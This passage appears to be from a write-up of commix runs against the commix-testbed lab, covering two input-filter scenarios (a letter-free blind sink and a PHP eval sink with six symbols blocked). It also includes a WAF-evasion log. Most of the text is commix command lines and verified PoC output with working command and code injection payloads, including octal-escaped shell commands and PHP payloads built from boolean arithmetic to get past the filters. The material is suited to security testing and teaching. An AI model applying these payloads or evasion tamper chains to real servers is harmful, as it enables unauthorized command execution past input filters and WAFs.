[warning] Still being blocked, so stepping the evasion up to the 'rev', 'randomcase', 'xforwardedfor', 'dollaratsigns', 'space2htab' tamper scripts.
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] Bypassed the WAF/IPS by using the 'rev', 'randomcase', 'xforwardedfor', 'dollaratsigns', 'space2htab' tamper scripts.
```

---

#### 16. [no_letters.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_letters.php)  
A blind sink rejects the value outright if it contains a single ASCII letter, upper or lower case - every digit, separator and quoting character still passes through untouched, and `exec()` runs the command through `bash` rather than the target's own default shell. ANSI-C quoting spells a word out as `$'\NNN\NNN...'`, one octal escape per character, nothing but digits and a backslash - `ansiquoteoctal` reaches it directly. Against a stricter POSIX shell without this quoting (e.g. `dash`), the only letter-free primitive left is filename globbing - `?` matching any one character, resolved by the shell itself against `/bin` - which `noletters` falls back to, though it only lands where no other file in `/bin` shares the glob's length, and gives up outright wherever one does.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_letters.php" --data="addr=127.0.0.1" --tamper="ansiquoteoctal"
```

**PoC (verified against commix-testbed):**

```text
Identified the following injection point(s) with a total of 65 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: $'\170';$'\145\143\150\157' $'\104\123\121\130\105\114'$((72+83))$($'\145\143\150\157' $'\104\123\121\130\105\114')$'\104\123\121\130\105\114';

 * Technique: File-based
 * Type: Blind command injection
 * Payload: $'\170';$'\145\143\150\157' $'\101\103\131\126\112\110' >$'\057\166\141\162\057\167\167\167\057\150\164\155\154\057\101\103\131\126\112\110\056\164\170\164';
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

---

#### 17. [no_symbols_eval.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_symbols_eval.php)  
A PHP `eval()` sink rejects the value if it contains a quote of either kind, a digit, an underscore, a dollar sign, a semicolon or a space - six characters blocked at once, ruling out a literal number, a variable reference, a string and the usual way of ending one statement and starting the next, all in a single rule. None of the six is actually needed to run PHP code: a closing `?>` tag ends a statement exactly as `;` would; a literal integer is `true` added to itself that many times, a boolean the moment arithmetic touches it; and an empty string is the keyword `NULL`, read back as the same nothing once `.` concatenation touches it. `phpnosymbols` rewrites a payload for exactly these three symbols, paired with `space2htab` for the filtered space and `--skip-calc` since the decision payload's own arithmetic probe would otherwise still carry a `$` inside the shell command it runs.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_symbols_eval.php" --data="addr=x" --eval=php --tamper="phpnosymbols,space2htab" --skip-calc
```

**PoC (verified against commix-testbed, all four techniques confirmed):**

```text
Identified the following injection point(s) with a total of 320 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: x.print(`echo	FYIJAB`.`echo	FYIJAB`.`echo	FYIJAB`)?>

 * Technique: Boolean-based
 * Type: Blind code injection
 * Payload: x.((strlen(rtrim(`echo	XNWRWN`))==(true+true+true+true+true+true))?NULL:exit())?>

 * Technique: Time-based
 * Type: Blind code injection
 * Payload: x.sleep((true+true+true+true+true)*((true+true+true+true+true+true)==strlen(rtrim(`echo	WYLWFQ`))))?>

 * Technique: File-based
 * Type: Blind code injection
 * Payload: JVM.`echo	IPDTCV	>/tmp/KQAVMT.txt`.((strlen(rtrim(`cat	/tmp/KQAVMT.txt`))==(true+true+true+true+true+true))?NULL:exit())?>
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```